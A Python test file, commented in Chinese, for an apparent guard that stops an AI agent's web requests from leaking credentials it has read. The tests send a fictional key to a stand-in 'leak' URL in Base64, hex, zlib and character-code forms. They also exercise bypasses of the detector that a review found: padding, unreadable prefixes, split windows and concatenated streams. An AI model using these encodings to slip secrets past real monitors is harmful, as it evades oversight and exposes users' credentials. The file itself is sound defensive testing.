"""凭证编码表示回归：归一化与有界多层解码覆盖的变换，以及必须保持放行的良性载荷。

全部数据为虚构值，用例清单见 tests/fixtures/encoding_cases.json。
未覆盖的变换（任意替换密码、加密、分割传输、模型改写）仍是已知局限，
这里只断言清单内的行为，不声称任意变换都能识别。
"""
import base64
import json
import unittest
import zlib

from agent_immunity import DynamicImmunityEngine, Policy, ToolCall, ToolResult
from agent_immunity.core.taint_tracker import TaintTracker, TrackingLimit, UnverifiedPayload
from tests.support import FIXTURES, policy_data, temporary_directory

CASES = json.loads((FIXTURES / "encoding_cases.json").read_text(encoding="utf-8"))
ORIGIN = "https://example.invalid"


class CredentialEncodingTests(unittest.TestCase):
    def setUp(self):
        self.temporary = temporary_directory()
        self.addCleanup(self.temporary.cleanup)

    def seeded_engine(self):
        """先把虚构凭证写进会话污点库，再返回引擎。"""
        engine = DynamicImmunityEngine(
            Policy.from_dict(policy_data(self.temporary.name, origin=ORIGIN)))
        decision = engine.begin(ToolCall("seed-1", "read_file", {"path": "secret.txt"}))
        self.assertTrue(decision.allowed, decision)
        engine.complete("seed-1", ToolResult({"content": [
            {"type": "text", "text": "api_key=" + CASES["secret"]}]}))
        self.assertEqual(engine.taint_tracker.secret_count, 1)
        return engine

    def sink_decision(self, case):
        engine = self.seeded_engine()
        return engine.begin(ToolCall(
            "sink-1", "web_request", {"url": case["url"], **case["arguments"]}))

    def test_blocked_encodings_are_denied(self):
        for case in CASES["blocked"]:
            with self.subTest(case=case["id"]):
                decision = self.sink_decision(case)
                self.assertFalse(decision.allowed, case["id"])
                self.assertEqual(decision.code, "SENSITIVE_FLOW")

    def test_allowed_payloads_still_pass(self):
        for case in CASES["allowed"]:
            with self.subTest(case=case["id"]):
                decision = self.sink_decision(case)
                self.assertTrue(decision.allowed, f"{case['id']}: {decision.code}")

    def test_no_tracked_secret_means_no_credential_denial(self):
        """未跟踪到凭证时，编码表示本身不应被拒；只有明文形态例外。"""
        recognized = set(CASES["pattern_recognized"])
        for case in CASES["blocked"]:
            if case["id"] in recognized:
                continue
            with self.subTest(case=case["id"]):
                engine = DynamicImmunityEngine(
                    Policy.from_dict(policy_data(self.temporary.name, origin=ORIGIN)))
                decision = engine.begin(ToolCall(
                    "sink-1", "web_request", {"url": case["url"], **case["arguments"]}))
                self.assertTrue(decision.allowed, f"{case['id']}: {decision.code}")


class PaddedEncodingTests(unittest.TestCase):
    """填充不得关闭任何解码层。

    历史上参数超过解码上限时该层直接返回空结果，攻击者只需追加填充就能让
    全部编码检测失效；超长载荷现按重叠窗口扫描，截断的压缩流按失败关闭。
    """

    PAD = 70000

    def setUp(self):
        self.temporary = temporary_directory()
        self.addCleanup(self.temporary.cleanup)

    def decide(self, payload):
        engine = DynamicImmunityEngine(
            Policy.from_dict(policy_data(self.temporary.name, origin=ORIGIN)))
        decision = engine.begin(ToolCall("seed-1", "read_file", {"path": "secret.txt"}))
        self.assertTrue(decision.allowed, decision)
        engine.complete("seed-1", ToolResult({"content": [
            {"type": "text", "text": "api_key=" + CASES["secret"]}]}))
        return engine.begin(ToolCall(
            "sink-1", "web_request", {"url": ORIGIN + "/leak", "payload": payload}))

    def test_padding_cannot_disable_any_encoding_layer(self):
        # 空白是最通用的填充：归一化、Base64 的 validate=False 与十六进制的紧凑化都会剥离它。
        for case in CASES["blocked"]:
            payload = case["arguments"]["payload"] + " " * self.PAD
            with self.subTest(case=case["id"]):
                decision = self.decide(payload)
                self.assertFalse(decision.allowed, f"{case['id']} 被填充绕过了")

    def test_padded_charcodes_array_is_still_detected(self):
        codes = [ord(char) for char in CASES["secret"]] + [65] * 9000
        decision = self.decide(json.dumps(codes))
        self.assertFalse(decision.allowed, "字符码数组被填充绕过了")

    def test_truncated_compressed_payload_fails_closed(self):
        # 凭证位于解压上限之后：截断输出意味着没检查完，必须拒绝而不是放行。
        blob = zlib.compress(("A" * 200000 + CASES["secret"]).encode("utf-8"))
        decision = self.decide(base64.b64encode(blob).decode("ascii"))
        self.assertFalse(decision.allowed, "解压输出被截断却放行了")
        # 与 ARGUMENTS_DENIED 分开：调用方据此判断该改参数还是该改可验证范围。
        self.assertEqual(decision.code, "UNVERIFIED_PAYLOAD")

    def test_large_benign_payload_still_passes(self):
        decision = self.decide("A" * 200000)
        self.assertTrue(decision.allowed, f"良性大载荷被误拒: {decision.code}")

    def test_oversized_arguments_remain_arguments_denied(self):
        # UNVERIFIED_PAYLOAD 只留给"检查没做完"；策略上限拒掉的是参数本身。
        data = policy_data(self.temporary.name, origin=ORIGIN)
        data["max_bytes"] = 1024
        engine = DynamicImmunityEngine(Policy.from_dict(data))
        decision = engine.begin(ToolCall("sink-1", "web_request",
                                          {"url": ORIGIN + "/leak", "payload": "A" * 4096}))
        self.assertEqual(decision.code, "ARGUMENTS_DENIED")

    def test_unverified_payload_does_not_mask_a_confirmed_credential(self):
        # 一段文本没检查完不能掩盖另一段文本里已经确认的凭证：审计与告警要看到 SENSITIVE_FLOW。
        secret = "hunter2hunter2hunter2"  # 不匹配内置模式，只能靠已知凭证变体命中
        engine = DynamicImmunityEngine(
            Policy.from_dict(policy_data(self.temporary.name, origin=ORIGIN)))
        self.assertTrue(engine.begin(ToolCall("seed-1", "read_file", {"path": "secret.txt"})).allowed)
        engine.complete("seed-1", ToolResult({"content": [
            {"type": "text", "text": "api_key=" + secret}]}))
        blob = base64.b64encode(zlib.compress(b"A" * 200000)).decode("ascii")
        decision = engine.begin(ToolCall("sink-1", "web_request",
                                          {"url": ORIGIN + "/" + secret, "payload": blob}))
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.code, "SENSITIVE_FLOW")

    def test_nesting_depth_limit_is_not_an_unverified_payload(self):
        # 嵌套过深同样属于"没检查完"，但它由 TrackingLimit 表达，仍归 ARGUMENTS_DENIED。
        tracker = TaintTracker()
        tracker.observe("read_file", {"api_key": "hunter2hunter2hunter2"})
        nested = "x"
        for _ in range(40):
            nested = {"k": nested}
        with self.assertRaises(TrackingLimit) as caught:
            tracker.contains_sensitive({"payload": nested})
        self.assertNotIsInstance(caught.exception, UnverifiedPayload)


class GateBypassTests(unittest.TestCase):
    """可读性闸门与"整窗纯净"要求不得成为关闭解码层的开关。

    独立对抗复核发现：闸门只对解码结果前 4096 字节取样，因此 5 个不可打印字节就能让
    Base64 / 十六进制 / zlib 三层整体失效；字符码数组要求整段文本是完整 JSON 数组，
    加一个字符或被窗口切开即失效；zlib 多流拼接时后续流进 unused_data 被整段丢弃。
    """

    def setUp(self):
        self.temporary = temporary_directory()
        self.addCleanup(self.temporary.cleanup)

    def decide(self, payload):
        engine = DynamicImmunityEngine(
            Policy.from_dict(policy_data(self.temporary.name, origin=ORIGIN)))
        decision = engine.begin(ToolCall("seed-1", "read_file", {"path": "secret.txt"}))
        self.assertTrue(decision.allowed, decision)
        engine.complete("seed-1", ToolResult({"content": [
            {"type": "text", "text": "api_key=" + CASES["secret"]}]}))
        return engine.begin(ToolCall(
            "sink-1", "web_request", {"url": ORIGIN + "/leak", "payload": payload}))

    def test_unreadable_prefix_cannot_disable_a_layer(self):
        secret = CASES["secret"].encode("utf-8")
        payloads = {
            "base64": base64.b64encode(b"\x00" * 5 + secret).decode("ascii"),
            "base64 长前缀": base64.b64encode(b"\x00" * 5000 + secret).decode("ascii"),
            "hex": (b"\x00" * 700 + secret).hex(),
            "zlib": base64.b64encode(zlib.compress(b"\x00" * 4096 + secret)).decode("ascii"),
        }
        for label, payload in payloads.items():
            with self.subTest(layer=label):
                decision = self.decide(payload)
                self.assertFalse(decision.allowed, f"{label} 层被不可读前缀关掉了")

    def test_charcodes_array_survives_surrounding_text(self):
        array = json.dumps([ord(char) for char in CASES["secret"]])
        for label, payload in {"前缀": "x" + array, "后缀": array + "x"}.items():
            with self.subTest(position=label):
                decision = self.decide(payload)
                self.assertFalse(decision.allowed, f"字符码数组被{label}字符关掉了")

    def test_charcodes_array_split_across_windows(self):
        codes = [ord(char) for char in CASES["secret"]] + [65] * 16360
        decision = self.decide(json.dumps(codes))
        self.assertFalse(decision.allowed, "跨窗口的字符码数组被关掉了")

    def test_concatenated_zlib_streams_fail_closed(self):
        blob = zlib.compress(b"junk") + zlib.compress(CASES["secret"].encode("utf-8"))
        decision = self.decide(base64.b64encode(blob).decode("ascii"))
        self.assertFalse(decision.allowed, "拼接的第二个 zlib 流未被检查就放行了")

    def test_non_hex_character_cannot_disable_hex_layer(self):
        inner = base64.b64encode(CASES["secret"].encode("utf-8")).decode("ascii")
        payload = inner.encode("ascii").hex() + "41" * 20000 + "!" + "41" * 20000
        decision = self.decide(payload)
        self.assertFalse(decision.allowed, "窗口内一个非十六进制字符关掉了整层")

    def test_base64_alignment_offset_is_always_tried(self):
        payload = "A" + base64.b64encode(CASES["secret"].encode("utf-8")).decode("ascii")
        decision = self.decide(payload)
        self.assertFalse(decision.allowed, "字母表内前缀打乱对齐后未被补试")

    def test_benign_payloads_are_not_denied_by_the_loosened_gates(self):
        benign = {
            "普通文本": "quarterly report 2026, revenue up 12%",
            "长十六进制串": "deadbeef" * 5000,
            "长 Base64 串": base64.b64encode(b"hello world " * 5000).decode("ascii"),
            "长数字列表": ",".join(str(index) for index in range(20000)),
            "长 CJK 文本": "中" * 20000,
        }
        for label, payload in benign.items():
            with self.subTest(payload=label):
                decision = self.decide(payload)
                self.assertTrue(decision.allowed, f"{label} 被误拒: {decision.code}")


if __name__ == "__main__":
    unittest.main()
